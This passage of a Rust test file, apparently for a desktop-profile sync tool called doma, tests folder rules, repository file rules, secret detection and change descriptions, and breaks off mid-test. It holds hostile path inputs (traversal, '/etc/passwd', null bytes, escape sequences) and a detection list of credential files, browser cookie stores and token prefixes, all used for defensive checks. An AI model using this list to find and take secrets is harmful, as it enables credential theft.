//! The promises of docs/PROFILES.md, docs/SECURITY.md and docs/DESIGN.md that need only rules and words.

use doma_profile::*;
use std::collections::BTreeMap;

fn setup() -> Setup {
    toml("schema = 1\nname = \"Animation studio\"\nbuild = \"1.0\"")
}

fn toml(text: &str) -> Setup {
    toml::from_str(text).unwrap_or_else(|e| panic!("{e}\n{text}"))
}

/// The start of every profile, and `rest`.
fn with(rest: &str) -> Setup {
    toml(&format!(
        "schema = 1\nname = \"Animation studio\"\nbuild = \"1.0\"\n{rest}"
    ))
}

fn texts(old: &Setup, new: &Setup) -> Vec<String> {
    let list = differences(old, new);
    list.into_iter().map(|d| d.text).collect()
}

/// The only difference between the two.
#[track_caller]
fn only(old: &Setup, new: &Setup) -> Difference {
    let mut list = differences(old, new);
    assert_eq!(list.len(), 1, "{list:?}");
    list.remove(0)
}

mod folders_to_keep {
    use super::*;

    fn state(rules: &[&str], folder: &str) -> FolderState {
        let rules: Vec<String> = rules.iter().map(|rule| rule.to_string()).collect();
        folder_state(&rules, folder)
    }

    fn inherited(from: &str) -> FolderState {
        FolderState::Inherited { from: from.into() }
    }

    // Every row of the table in docs/PROFILES.md, "Folders to keep".

    #[test]
    fn row_1_no_rule() {
        assert_eq!(state(&[], "~/Sample"), FolderState::Temporary);
    }

    #[test]
    fn row_2_its_own_rule() {
        assert_eq!(state(&["~/Sample"], "~/Sample"), FolderState::Persistent);
    }

    #[test]
    fn row_3_a_rule_above_it() {
        assert_eq!(
            state(&["~/Sample"], "~/Sample/Projects"),
            inherited("~/Sample")
        );
    }

    #[test]
    fn row_4_a_rule_below_it() {
        assert_eq!(
            state(&["~/Sample/Projects"], "~/Sample"),
            FolderState::Temporary
        );
    }

    #[test]
    fn row_5_its_own_rule_and_none_above() {
        assert_eq!(
            state(&["~/Sample/Projects"], "~/Sample/Projects"),
            FolderState::Persistent
        );
    }

    #[test]
    fn row_6_its_own_rule_and_one_above() {
        for rules in [
            ["~/Sample", "~/Sample/Projects"],
            ["~/Sample/Projects", "~/Sample"],
        ] {
            assert_eq!(state(&rules, "~/Sample/Projects"), FolderState::Persistent);
        }
    }

    #[test]
    fn row_7_a_rule_matches_whole_folder_names() {
        assert_eq!(state(&["~/Samp"], "~/Sample"), FolderState::Temporary);
        assert_eq!(state(&["~/Sample"], "~/Samp"), FolderState::Temporary);
        assert_eq!(
            state(&["~/Sample"], "~/Sample 2/Projects"),
            FolderState::Temporary
        );
    }

    #[test]
    fn tests_check_for_these_values() {
        assert_eq!(state(&[], "~/Sample").value(), "temporary");
        assert_eq!(state(&["~/Sample"], "~/Sample").value(), "persistent");
        assert_eq!(
            state(&["~/Sample"], "~/Sample/Projects").value(),
            "inherited"
        );
        assert_eq!(
            serde_json::to_value(state(&["~/Sample"], "~/Sample/Projects")).unwrap(),
            serde_json::json!({ "state": "inherited", "from": "~/Sample" })
        );
    }

    #[test]
    fn a_folder_is_kept_with_the_closest_one_above() {
        let rules = ["~/a/b", "~/a", "~/a/b/c/d/e"];
        assert_eq!(state(&rules, "~/a/b/c/d"), inherited("~/a/b"));
        assert_eq!(state(&rules, "~/a/x"), inherited("~/a"));
    }

    #[test]
    fn capital_letters_make_another_folder() {
        assert_eq!(state(&["~/sample"], "~/Sample"), FolderState::Temporary);
    }

    #[test]
    fn a_slash_at_the_end_changes_nothing() {
        assert_eq!(state(&["~/Sample/"], "~/Sample"), FolderState::Persistent);
        assert_eq!(state(&["~/Sample"], "~/Sample/"), FolderState::Persistent);
        assert_eq!(
            state(&["~/Sample/"], "~/Sample/Projects"),
            inherited("~/Sample")
        );
    }

    #[test]
    fn a_rule_that_is_refused_keeps_nothing() {
        for rule in [
            "",
            "~",
            "/",
            "~/..",
            "~/x/../Sample",
            "~//Sample",
            "/home/amber/Sample",
            "Sample",
        ] {
            assert_eq!(
                state(&[rule], "~/Sample"),
                FolderState::Temporary,
                "{rule:?}"
            );
        }
    }

    #[test]
    fn a_path_out_of_a_kept_folder_is_not_kept() {
        assert_eq!(
            state(&["~/Sample"], "~/Sample/../Private"),
            FolderState::Temporary
        );
        assert_eq!(state(&["~/"], "/etc"), FolderState::Temporary);
        assert_eq!(state(&["~/"], "~/../eve"), FolderState::Temporary);
    }

    #[test]
    fn whatever_is_in_a_kept_folder_is_kept_with_it() {
        // Nobody can write a rule for these, but they exist, and they stay.
        let long = format!("~/Sample/{}", "x/".repeat(5000));
        for folder in [
            "~/Sample/a\nb",
            "~/Sample//Projects",
            "~/Sample/./Projects",
            &long,
        ] {
            assert_eq!(state(&["~/Sample"], folder), inherited("~/Sample"));
        }
    }

    #[test]
    fn the_whole_home_folder_can_be_kept() {
        // Not a good idea, but the owner has the last word.
        assert_eq!(check_folder("~/").as_deref(), Ok("~/"));
        assert_eq!(state(&["~/"], "~/"), FolderState::Persistent);
        assert_eq!(state(&["~/"], "~/Sample"), inherited("~/"));
        assert_eq!(
            state(&["~/", "~/Sample"], "~/Sample/Projects"),
            inherited("~/Sample")
        );
    }

    #[test]
    fn the_profile_itself_is_always_kept() {
        for rules in [&[][..], &["~/.config"], &["~/.config/doma"], &["~/"]] {
            assert_eq!(state(rules, "~/.config/doma"), FolderState::Persistent);
            assert_eq!(
                state(rules, "~/.config/doma/assets"),
                FolderState::Persistent
            );
        }
        assert_eq!(state(&[], "~/.config"), FolderState::Temporary);
        assert_eq!(state(&[], "~/.config/domain"), FolderState::Temporary);
    }

    #[test]
    fn a_new_profile_keeps_personal_folders_and_app_data() {
        let folders = default_folders();
        assert_eq!(
            folders,
            [
                "~/Desktop",
                "~/Documents",
                "~/Downloads",
                "~/Music",
                "~/Pictures",
                "~/Projects",
                "~/Videos",
                "~/.config",
                "~/.local/share",
                "~/.local/state",
                "~/.ssh",
                "~/.gnupg",
            ]
        );
        for folder in &folders {
            assert_eq!(check_folder(folder).as_ref(), Ok(folder));
            assert_eq!(folder_state(&folders, folder), FolderState::Persistent);
        }
        assert_eq!(folder_state(&folders, "~/.cache"), FolderState::Temporary);
        assert_eq!(folder_state(&folders, "~/.local"), FolderState::Temporary);
    }

    #[test]
    fn a_path_gets_its_canonical_form() {
        for (given, canonical) in [
            ("~/Sample", "~/Sample"),
            ("~/Sample/", "~/Sample"),
            ("~/Sample/Projects/", "~/Sample/Projects"),
            ("~/My films/Übung", "~/My films/Übung"),
            ("~/...", "~/..."),
            ("~/a..b", "~/a..b"),
            ("~/~", "~/~"),
        ] {
            assert_eq!(check_folder(given).as_deref(), Ok(canonical));
            assert_eq!(check_folder(canonical).as_deref(), Ok(canonical));
        }
    }

    #[test]
    fn a_refusal_names_the_path_and_a_way_out() {
        for (given, message) in [
            (
                "/home/anna/Documents",
                r#""/home/anna/Documents" has to start with "~/". Did you mean "~/Documents"?"#,
            ),
            (
                "Documents",
                r#""Documents" has to start with "~/". Did you mean "~/Documents"?"#,
            ),
            ("~", r#""~" has to start with "~/". Did you mean "~/"?"#),
            (
                "/etc",
                r#""/etc" has to start with "~/", because it has to be in your home folder"#,
            ),
            (
                "",
                r#""" has to start with "~/", because it has to be in your home folder"#,
            ),
            (
                "~/a/../b",
                r#""~/a/../b" can't contain "..". Write the path without it"#,
            ),
            (
                "~/a/./b",
                r#""~/a/./b" can't contain a "." between slashes. Leave it out"#,
            ),
            (
                "~/a//b",
                r#""~/a//b" has an empty name in it. Write a single "/" between two names"#,
            ),
            (
                "~/a\nb",
                r#""~/a\nb" contains a line break or another invisible character. Rename the folder first"#,
            ),
        ] {
            let problem = check_folder(given).unwrap_err();
            assert_eq!(problem.message, message);
            assert_eq!(problem.code, "bad-folder");
        }
    }

    #[test]
    fn hostile_paths_are_refused() {
        let long_name = format!("~/{}", "x".repeat(256));
        let long_path = format!("~/{}", "x/".repeat(50_000));
        for path in [
            "~",
            "~/.",
            "~/..",
            "~/../amber",
            "~/a/..",
            "~/a/../..",
            "~root/x",
            "~amber",
            "..",
            ".",
            "/",
            "//",
            "~//",
            "\\~/a",
            " ~/a",
            "$HOME/a",
            "~/a\0",
            "~/\0",
            "file:///home",
            "~\n/a",
            "~/\u{1b}[2J",
            "~/a//",
            &long_name,
            &long_path,
        ] {
            let Err(problem) = check_folder(path) else {
                panic!("{path:?} was accepted");
            };
            assert!(problem.message.chars().count() < 200, "{}", problem.message);
            assert!(
                !problem.message.contains(char::is_control),
                "{:?}",
                problem.message
            );
        }
        assert!(check_folder(&format!("~/{}", "x".repeat(255))).is_ok());
    }

    #[test]
    fn a_name_that_reads_backwards_is_shown_as_it_is() {
        let problem = check_folder("~/a\u{202e}b/../c").unwrap_err();
        assert!(
            problem.message.starts_with(r#""~/a\u{202e}b/../c""#),
            "{}",
            problem.message
        );
    }
}

mod files_in_the_repository {
    use super::*;

    const INCLUDED: FileRule = FileRule {
        include: true,
        encrypted: false,
    };
    const ENCRYPTED: FileRule = FileRule {
        include: true,
        encrypted: true,
    };
    const EXCLUDED: FileRule = FileRule {
        include: false,
        encrypted: false,
    };

    fn rules(list: &[(&str, FileRule)]) -> BTreeMap<String, FileRule> {
        list.iter()
            .map(|(path, rule)| (path.to_string(), *rule))
            .collect()
    }

    /// The example in docs/PROFILES.md, "Files in your repository".
    fn example() -> BTreeMap<String, FileRule> {
        with("[files]\n\"~/test.txt\" = { include = true }\n\"~/.aws/credentials\" = { include = true, encrypted = true }\n\"~/Projects/film\" = { include = true }\n\"~/Projects/film/contract.pdf\" = { include = false }").files
    }

    #[track_caller]
    fn check(rules: &BTreeMap<String, FileRule>, path: &str, expected: Option<(&str, FileRule)>) {
        let expected = expected.map(|(entry, rule)| (entry.to_string(), rule));
        assert_eq!(file_rule(rules, path), expected, "{path}");
    }

    #[test]
    fn nothing_is_included_until_you_say_so() {
        check(&BTreeMap::new(), "~/test.txt", None);
        check(&example(), "~/notes.txt", None);
        check(&example(), "~/Projects", None);
        check(&example(), "~/.aws", None);
        check(&example(), "~/.aws/config", None);
    }

    #[test]
    fn a_file_has_its_own_entry() {
        check(&example(), "~/test.txt", Some(("~/test.txt", INCLUDED)));
        check(
            &example(),
            "~/.aws/credentials",
            Some(("~/.aws/credentials", ENCRYPTED)),
        );
    }

    #[test]
    fn a_folder_counts_for_everything_in_it_hidden_files_too() {
        let film = Some(("~/Projects/film", INCLUDED));
        check(&example(), "~/Projects/film", film);
        check(&example(), "~/Projects/film/shots.csv", film);
        check(&example(), "~/Projects/film/.hidden/deep/down", film);
    }

    #[test]
    fn the_closest_entry_wins() {
        check(
            &example(),
            "~/Projects/film/contract.pdf",
            Some(("~/Projects/film/contract.pdf", EXCLUDED)),
        );
        let nested = rules(&[
            ("~/a", INCLUDED),
            ("~/a/b", ENCRYPTED),
            ("~/a/b/c", EXCLUDED),
            ("~/a/b/c/d", INCLUDED),
        ]);
        check(&nested, "~/a/x", Some(("~/a", INCLUDED)));
        check(&nested, "~/a/b/x", Some(("~/a/b", ENCRYPTED)));
        check(&nested, "~/a/b/c/x", Some(("~/a/b/c", EXCLUDED)));
        check(&nested, "~/a/b/c/d/x", Some(("~/a/b/c/d", INCLUDED)));
    }

    #[test]
    fn whole_names_match() {
        check(&example(), "~/Projects/film 2/x", None);
        check(&example(), "~/Projects/fil", None);
        check(&example(), "~/test.txt.bak", None);
        check(&example(), "~/Projects/Film/x", None);
    }

    #[test]
    fn a_path_that_leaves_the_folder_is_not_included() {
        for path in [
            "~/Projects/film/../secret",
            "/etc/passwd",
            "",
            "~",
            "~/",
            "~/Projects/film/..",
            "~/a\0",
        ] {
            check(&example(), path, None);
        }
    }

    #[test]
    fn a_strange_name_is_included_with_its_folder() {
        // Otherwise the file would be missing on the other computers, and nobody would say so.
        let film = Some(("~/Projects/film", INCLUDED));
        check(&example(), "~/Projects/film/a\nb.txt", film);
        check(&example(), "~/Projects/film/\u{1b}[2J", film);
        // And no spelling gets around an entry.
        let contract = Some(("~/Projects/film/contract.pdf", EXCLUDED));
        check(&example(), "~/Projects/film//contract.pdf", contract);
        check(&example(), "~/Projects/film/./contract.pdf", contract);
    }

    #[test]
    fn of_two_spellings_the_one_that_shows_less_counts() {
        let twice = rules(&[("~/a", EXCLUDED), ("~/a/", INCLUDED)]);
        check(&twice, "~/a/x", Some(("~/a", EXCLUDED)));
        let twice = rules(&[("~/a", INCLUDED), ("~/a/", ENCRYPTED)]);
        check(&twice, "~/a/x", Some(("~/a/", ENCRYPTED)));
    }

    #[test]
    fn domas_own_folders_are_never_in_the_repository() {
        // One holds the repository, the other the key that opens the secrets.
        let all = rules(&[
            ("~/", INCLUDED),
            ("~/.config", INCLUDED),
            ("~/.local/state/doma", INCLUDED),
        ]);
        for path in [
            "~/.config/doma",
            "~/.config/doma/doma.toml",
            "~/.local/state/doma/key",
        ] {
            check(&all, path, None);
        }
        check(&all, "~/.config/domain", Some(("~/.config", INCLUDED)));
        check(&all, "~/.local/state/other", Some(("~/", INCLUDED)));
    }

    #[test]
    fn an_entry_nobody_understands_includes_nothing() {
        // It could be the one that keeps the contract out of a share.
        let mut rules = example();
        rules.insert("~/Projects/x/../film/budget.ods".into(), EXCLUDED);
        check(&rules, "~/Projects/film/budget.ods", None);
        check(&rules, "~/test.txt", None);
    }
}

mod files_that_hold_keys {
    use super::*;

    const SSH_KEY: &[u8] =
        b"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\n";

    #[track_caller]
    fn suspicious(path: &str, head: &[u8]) -> String {
        looks_secret(path, head).unwrap_or_else(|| panic!("{path} looks harmless"))
    }

    #[track_caller]
    fn harmless(path: &str, head: &[u8]) {
        assert_eq!(looks_secret(path, head), None, "{path}");
    }

    #[test]
    fn the_two_examples_from_the_docs() {
        assert_eq!(
            suspicious("~/Projects/film/.env", b""),
            "Files with this name usually hold passwords."
        );
        assert_eq!(
            suspicious("~/.ssh/id_ed25519", b""),
            "SSH keys are usually in this folder."
        );
        assert_eq!(
            suspicious("~/Projects/film/notes", SSH_KEY),
            "It contains a private key."
        );
    }

    #[test]
    fn well_known_names() {
        for path in [
            "~/.aws/credentials",
            "~/.netrc",
            "~/.git-credentials",
            "~/.pgpass",
            "~/web/.env.production",
            "~/web/prod.env",
            "~/web/.envrc",
            "~/.ssh/id_rsa",
            "~/.ssh/doma_ed25519",
            "~/backup/id_ecdsa",
            "~/.gnupg/secring.gpg",
            "~/.gnupg/private-keys-v1.d/0A1B.key",
            "~/.kube/config",
            "~/.docker/config.json",
            "~/.config/gh/hosts.yml",
            "~/.aws/sso/cache/0a1b.json",
            "~/passwords.kdbx",
            "~/Passwords.txt",
            "~/app/secrets.yaml",
            "~/cert.p12",
            "~/server.key",
            "~/server.pem",
            "~/.local/share/keyrings/login.keyring",
            "~/.mozilla/firefox/a.default/logins.json",
            "~/.config/google-chrome/Default/Cookies",
            "~/.config/google-chrome/Default/Login Data",
            "~/infra/terraform.tfstate",
            "~/.config/rclone/rclone.conf",
            "~/.authinfo",
            "~/.SSH/ID_RSA",
        ] {
            assert!(suspicious(path, b"").ends_with('.'), "a full sentence");
        }
    }

    #[test]
    fn the_reason_fits() {
        for (path, why) in [
            ("~/.ssh/work", "SSH keys are usually in this folder."),
            ("~/.ssh", "SSH keys are usually in this folder."),
            ("~/.ssh/", "SSH keys are usually in this folder."),
            ("~/.gnupg/pubring.kbx", "This folder holds your GnuPG keys."),
            ("~/.gnupg", "This folder holds your GnuPG keys."),
            (
                "~/.local/share/keyrings",
                "This folder usually holds your passwords.",
            ),
            (
                "~/web/.env.local",
                "Files with this name usually hold passwords.",
            ),
            ("~/.npmrc", "Files with this name usually hold passwords."),
            (
                "~/old/id_ed25519",
                "Files with this name usually hold a key.",
            ),
            ("~/server.p12", "Files with this name usually hold a key."),
            (
                "~/.config/gh/hosts.yml",
                "Files with this name usually hold a sign-in.",
            ),
        ] {
            assert_eq!(suspicious(path, b""), why, "{path}");
        }
        let age = b"# created: 2026-12-24\nAGE-SECRET-KEY-1QQQQ\n";
        assert_eq!(suspicious("~/keys.txt", age), "It contains an age key.");
    }

    #[test]
    fn everyday_files() {
        for path in [
            "~/test.txt",
            "~/Projects/film/shots.csv",
            "~/Pictures/harbor.jpg",
            "~/.ssh/id_ed25519.pub",
            "~/.ssh/config",
            "~/.ssh/known_hosts",
            "~/.ssh/authorized_keys",
            "~/web/.env.example",
            "~/web/.env.sample",
            "~/Recipes/Cookies",
            "~/environment.yaml",
            "~/keyboard.md",
            "~/monkey",
            "~/.config/doma/doma.toml",
            "~/secretary.txt",
            "~",
            "",
            "/",
        ] {
            harmless(path, b"");
        }
    }

    #[test]
    fn the_content_counts_whatever_the_name() {
        let token = |start: &str| {
            format!(
                "curl -H 'Authorization: Bearer {start}{}'",
                "a1B2".repeat(12)
            )
        };
        for text in [
            "-----BEGIN RSA PRIVATE KEY-----\n".to_string(),
            "-----BEGIN PRIVATE KEY-----\n".into(),
            "-----BEGIN ENCRYPTED PRIVATE KEY-----\n".into(),
            "-----BEGIN PGP PRIVATE KEY BLOCK-----\n".into(),
            "PuTTY-User-Key-File-3: ssh-ed25519\n".into(),
            "# created: today\nAGE-SECRET-KEY-1QQQQQQQQQQQQQQQQQQQQQQQQ\n".into(),
            "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n-----BEGIN PRIVATE KEY-----\n".into(),
            "aws = \"AKIAIOSFODNN7EXAMPLE\"".into(),
            token("ghp_"),
            token("github_pat_"),
            token("glpat-"),
            token("sk-ant-api03-"),
            token("xoxb-"),
            token("tskey-auth-"),
        ] {
            suspicious("~/Projects/film/render.py", text.as_bytes());
        }
        suspicious(
            "~/film.db",
            &[0x03, 0xd9, 0xa2, 0x9a, 0x67, 0xfb, 0x4b, 0xb5],
        );
    }

    #[test]
    fn a_public_certificate_or_presentation_is_no_key() {
        let certificate = b"-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n";
        harmless("~/server.pem", certificate);
        harmless("~/server.key", b"-----BEGIN PUBLIC KEY-----\n");
        harmless("~/Talks/pitch.key", b"PK\x03\x04\x14\x00");
        suspicious("~/server.pem", SSH_KEY);
        suspicious("~/id_ed25519.pub", SSH_KEY);
    }

    #[test]
    fn passwords_in_settings() {
        for (path, text) in [
            ("~/app.toml", "[db]\npassword = \"hunter2\"\n"),
            ("~/app.yaml", "db:\n  password: hunter2\n"),
            (
                "~/app.json",
                "{\"user\":\"amber\",\"password\":\"hunter2\"}",
            ),
            ("~/app.ini", "API_KEY=0123456789"),
            (
                "~/wg0.conf",
                "[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\n",
            ),
            (
                "~/home.nmconnection",
                "[wifi-security]\npsk=hunter2hunter2\n",
            ),
            ("~/.my.cnf", "[client]\npassword=hunter2\n"),
            (
                "~/.npmrc",
                "//registry.example.org/:_authToken=0123456789abcdef\n",
            ),
            (
                "~/app.conf",
                "url = postgres://amber:hunter2@db.example.org/film\n",
            ),
            ("~/notes.txt", "Router\nPassword: hunter2\n"),
            (
                "~/.bashrc",
                "alias ll='ls -l'\nexport GITHUB_TOKEN=hunter2hunter2hunter2\n",
            ),
            ("~/app.toml", "token = \"hunter2hunter2hunter2\"\n"),
            ("~/app.json", "{\"botToken\": \"hunter2hunter2hunter2\"}"),
            ("~/nas.conf", "[nas]\ntype = sftp\npass = hunter2\n"),
            ("~/app.ini", "DB_PASS=hunter2\n"),
            ("~/app.yaml", "smtpPass: hunter2\nport: 25\n"),
            ("~/.msmtprc", "account a\npassword hunter2\n"),
            ("~/.mbsyncrc", "IMAPAccount a\nPass hunter2\n"),
            ("~/app.ini", "password = $hunter2\n"),
            ("~/app.ini", "password = @hunter2\n"),
            ("~/app.ini", "password = %hunter2\n"),
            ("~/app.toml", "password = \"hunter2\"  # change me\n"),
            ("~/app.toml", "password = \"yourhunter2\"\n"),
            // What a login program compares with is worth guessing, too.
            ("~/app.toml", "password = \"$6$salt$hunter2\"\n"),
        ] {
            let why = suspicious(path, text.as_bytes());
            assert!(!why.contains("hunter2"), "never repeats it: {why}");
        }
    }

    #[test]
    fn a_gap_to_fill_is_no_password() {
        for (path, text) in [
            ("~/app.toml", "password = \"\"\n"),
            ("~/app.yaml", "password: ${DB_PASSWORD}\nsecret: null\n"),
            (
                "~/app.yaml",
                "password: <your password>\napi_key: your-key-here\n",
            ),
            ("~/app.ini", "; password = hunter2\n# password = hunter2\n"),
            ("~/app.ini", "password = ****\n"),
            (
                "~/app.conf",
                "url = https://example.org:8080/a@b\nurl = postgres://amber@db/film\n",
            ),
            ("~/app.conf", "url = postgres://amber:${PASSWORD}@db/film\n"),
            ("~/main.rs", "let password = read_line()?;\n"),
            (
                "~/render.py",
                "from sklearn import x  # sk-learn, hf_hub, npm_config\n",
            ),
            ("~/notes.txt", "The password is on the fridge.\n"),
            (
                "~/.bashrc",
                "export GITHUB_TOKEN=$(pass show github)\ntoken=$1\npass=\"$pass\"\nPWD=/home/amber/film\n",
            ),
            (
                "~/app.yaml",
                "token: ${{ secrets.GITHUB_TOKEN }}\ntoken: /run/secrets/a-long-name\npass: $DB_PASS1\n",
            ),
            (
                "~/app.toml",
                "password = \"\"  # fill this in\npassword = # or this\ntoken = \"$HOME/.token\"\n",
            ),
            (
                "~/app.ini",
                "password = @password@\npassword = %PASSWORD%\npassword = %(password)s\npassword = @{password}\n",
            ),
            // Words that only end the same way, and other things with the same name.
            (
                "~/app.toml",
                "bypass = \"never\"\ncompass = \"north\"\npad_token = \"<|end_of_the_text|>\"\nmax_token = 4096\n",
            ),
            ("~/report.json", "{\"pass\": 97, \"fail\": 3}"),
            (
                "~/notes.txt",
                "Second pass: done\nPassword reset\nToken: what stands for something\n",
            ),
            ("~/.msmtprc", "account a\npasswordeval \"pass show mail\"\n"),
        ] {
            harmless(path, text.as_bytes());
        }
    }

    #[test]
    fn an_encrypted_file_needs_no_second_layer() {
        harmless("~/web/.env", b"age-encryption.org/v1\n-> X25519 abc\n");
        harmless("~/web/.env.age", b"");
        harmless("~/passwords.txt", b"-----BEGIN PGP MESSAGE-----\n");
    }

    #[test]
    fn any_bytes_get_an_answer() {
        let mut state = 7u32;
        let noise: Vec<u8> = std::iter::repeat_with(|| {
            state = state.wrapping_mul(1_103_515_245).wrapping_add(12345);
            (state >> 16) as u8
        })
        .take(200_000)
        .collect();
        for path in [
            "~/a",
            "~/a.toml",
            "~/ü/ß.txt",
            "://",
            "~//",
            "\u{202e}",
            "a\0b",
        ] {
            for head in [
                &noise[..],
                &noise[..3],
                b"=",
                b":",
                b"://",
                b"@",
                b"://:@",
                b"-----BEGIN ",
                b"AKIA",
                "ghp_é".as_bytes(),
            ] {
                looks_secret(path, head);
            }
        }
    }
}

mod files_that_act_by_themselves {
    use super::*;

    #[test]
    fn commands_and_doors() {
        use ActsByItself::{LetsOthersIn, RunsCommands};
        for (path, expected) in [
            ("~/.bashrc", Some(RunsCommands)),
            ("~/.profile", Some(RunsCommands)),
            ("~/.config/systemd/user", Some(RunsCommands)),
            ("~/.config/systemd/user/sync.service", Some(RunsCommands)),
            ("~/.config/autostart/sync.desktop", Some(RunsCommands)),
            (
                "~/.local/share/applications/firefox.desktop",
                Some(RunsCommands),
            ),
            ("~/.ssh/authorized_keys", Some(LetsOthersIn)),
            // One of them can be in there.
            ("~/", Some(RunsCommands)),
            ("~/.config", Some(RunsCommands)),
            ("~/.config/", Some(RunsCommands)),
            ("~/.local/share", Some(RunsCommands)),
            ("~/.ssh", Some(LetsOthersIn)),
            ("~/test.txt", None),
            ("~/.bashrc.d", None),
            ("~/Projects/.bashrc", None),
            ("~/.config/app/settings.toml", None),
            ("~/.ssh/config", None),
            ("~/.local/state", None),
            ("~/../eve/.bashrc", None),
            ("", None),
        ] {
            assert_eq!(acts_by_itself(path), expected, "{path}");
        }
    }
}

mod differences_in_plain_words {
    use super::*;

    const BEFORE: &str = "schema = 1\nname = \"Animation studio\"\nbuild = \"1.0\"\n
        [appearance]\nwallpaper = { file = \"assets/default.jpg\", fit = \"fill\" }
        [software]\napps = [\"firefox\"]
        [services]\nprinting = true
        [keep]\nfolders = [\"~/Documents\", \"~/Projects\"]";
    const AFTER: &str = "schema = 1\nname = \"Animation studio\"\nbuild = \"1.0\"\n
        [appearance]\nwallpaper = { file = \"assets/harbor.jpg\", fit = \"fill\" }
        [software]\napps = [\"firefox\", \"blender\"]
        [services]\nprinting = true
        [keep]\nfolders = [\"~/Documents\", \"~/Projects\"]
        [[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"";

    #[test]
    fn set_up_my_animation_studio() {
        let list = differences(&toml(BEFORE), &toml(AFTER));
        let all = |key: &str, text: &str, activation| Difference {
            key: key.into(),
            text: text.into(),
            activation,
            sensitive: false,
            computers: vec![],
        };
        assert_eq!(
            list,
            [
                all(
                    "software.apps.blender",
                    "Blender installed",
                    Activation::Live
                ),
                all(
                    "shortcut.Super+B",
                    "Super + B opens Blender",
                    Activation::Live
                ),
                all(
                    "appearance.wallpaper",
                    "Wallpaper: harbor.jpg",
                    Activation::Live
                ),
            ]
        );
    }

    #[test]
    fn and_back_again() {
        assert_eq!(
            texts(&toml(AFTER), &toml(BEFORE)),
            [
                "Blender removed",
                "Super + B removed",
                "Wallpaper: default.jpg"
            ]
        );
    }

    #[test]
    fn the_same_setup_has_no_differences() {
        assert_eq!(differences(&toml(AFTER), &toml(AFTER)), []);
        let reordered = AFTER.replace(
            "[\"firefox\", \"blender\"]",
            "[\"blender\", \"firefox\", \"blender\"]",
        );
        assert_eq!(differences(&toml(AFTER), &toml(&reordered)), []);
    }

    #[test]
    fn titles_can_come_from_a_catalog() {
        let list = differences_with(&toml(BEFORE), &toml(AFTER), &|app| match app {
            "blender" => "Blender 5".into(),
            other => app_title(other),
        });
        assert_eq!(list[0].text, "Blender 5 installed");
        assert_eq!(list[1].text, "Super + B opens Blender 5");
    }

    #[test]
    fn two_packages_of_one_app_are_told_apart() {
        let apps = |names: &str| with(&format!("[software]\napps = [{names}]"));
        assert_eq!(
            texts(
                &apps("\"godot\", \"krita\""),
                &apps("\"godot_4\", \"krita\", \"blender\"")
            ),
            [
                "Godot (godot_4) installed",
                "Blender installed",
                "Godot (godot) removed"
            ]
        );
        // One of them stays.
        assert_eq!(
            texts(
                &apps("\"libreoffice\""),
                &apps("\"libreoffice\", \"libreoffice-stable\"")
            ),
            ["LibreOffice (libreoffice-stable) installed"]
        );
        // A shortcut can be all that changes.
        let opens = |name: &str| {
            with(&format!(
                "[software]\napps = [\"godot\", \"godot_4\"]\n[[shortcut]]\nkeys = \"Super+G\"\nopen = \"{name}\""
            ))
        };
        assert_eq!(
            texts(&opens("godot"), &opens("godot_4")),
            ["Super + G opens Godot (godot_4)"]
        );
        // An app that a shortcut opens is the same app, and not a second one.
        let both = with(
            "[software]\napps = [\"godot\"]\n[[shortcut]]\nkeys = \"Super+G\"\nopen = \"godot\"\n[[startup]]\nopen = \"godot\"",
        );
        assert_eq!(
            texts(&setup(), &both),
            [
                "Godot installed",
                "Super + G opens Godot",
                "Godot opens at sign-in"
            ]
        );
    }

    #[test]
    fn every_setting_has_words() {
        for (from, to, text) in [
            (
                "",
                "[taskbar]\npins = []",
                "No apps are pinned to the taskbar",
            ),
            (
                "[services]\nprinting = false",
                "[services]\nprinting = true",
                "Printing on",
            ),
            (
                "[services]\nprinting = true",
                "[services]\nprinting = false",
                "Printing off",
            ),
            ("[services]\nprinting = true", "", "Printing off"),
            (
                "[services]\nopen-sesame = true",
                "",
                "Open sesame: back to the default",
            ),
            (
                "[[shortcut]]\nkeys = \"Super+B\"\nopen = \"krita\"",
                "[[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"",
                "Super + B opens Blender",
            ),
            (
                "",
                "[[shortcut]]\nkeys = \"Ctrl+Alt+F\"\nopen = \"explorer\"",
                "Ctrl + Alt + F opens Explorer",
            ),
            (
                "",
                "[[shortcut]]\nkeys = \"Super+L\"\ndo = \"lock\"",
                "Super + L: lock",
            ),
            (
                "",
                "[[shortcut]]\nkeys = \"Super+W\"\ndo = \"close-window\"",
                "Super + W: close window",
            ),
            (
                "",
                "[[shortcut]]\nkeys = \"Super+W\"\ndo = \"nothing\"",
                "Super + W does nothing",
            ),
            ("", "[services]\ntailscale = true", "Tailscale on"),
            (
                "",
                "[printing]\ndrivers = [\"splix\"]",
                "Printer driver SpliX installed",
            ),
            (
                "[printing]\ndrivers = [\"epson-escpr2\"]",
                "",
                "Printer driver Epson ESC/P-R 2 removed",
            ),
            ("", "[services]\nbluetooth = false", "Bluetooth off"),
            (
                "",
                "[services]\ntailscale-incoming = false",
                "Incoming connections over Tailscale off",
            ),
            ("", "[system]\nkernel = \"latest\"", "Kernel: latest"),
            (
                "",
                "[keep]\nfolders = [\"~/\"]",
                "Your whole home folder is kept",
            ),
            (
                "[keep]\nfolders = [\"~/\", \"~/Sample\"]",
                "[keep]\nfolders = [\"~/\"]",
                "~/Sample is kept with your home folder",
            ),
            (
                "[appearance]\nwallpaper = { file = \"assets/a.jpg\" }",
                "[appearance]\nwallpaper = { file = \"assets/b.jpg\", fit = \"tile\" }",
                "Wallpaper: b.jpg, tiled",
            ),
            (
                "",
                "[[startup]]\nopen = \"thunderbird\"",
                "Thunderbird opens at sign-in",
            ),
            (
                "[[startup]]\nopen = \"thunderbird\"",
                "",
                "Thunderbird no longer opens at sign-in",
            ),
            (
                "[[startup]]\nrun = \"sync\"",
                "",
                "No longer runs at sign-in: sync",
            ),
            (
                "[appearance]\nwallpaper = { file = \"assets/harbor.jpg\" }",
                "",
                "Wallpaper: Lake",
            ),
            (
                "[appearance]\nwallpaper = { file = \"assets/harbor.jpg\" }",
                "[appearance]\nwallpaper = { file = \"assets/harbor.jpg\", fit = \"center\" }",
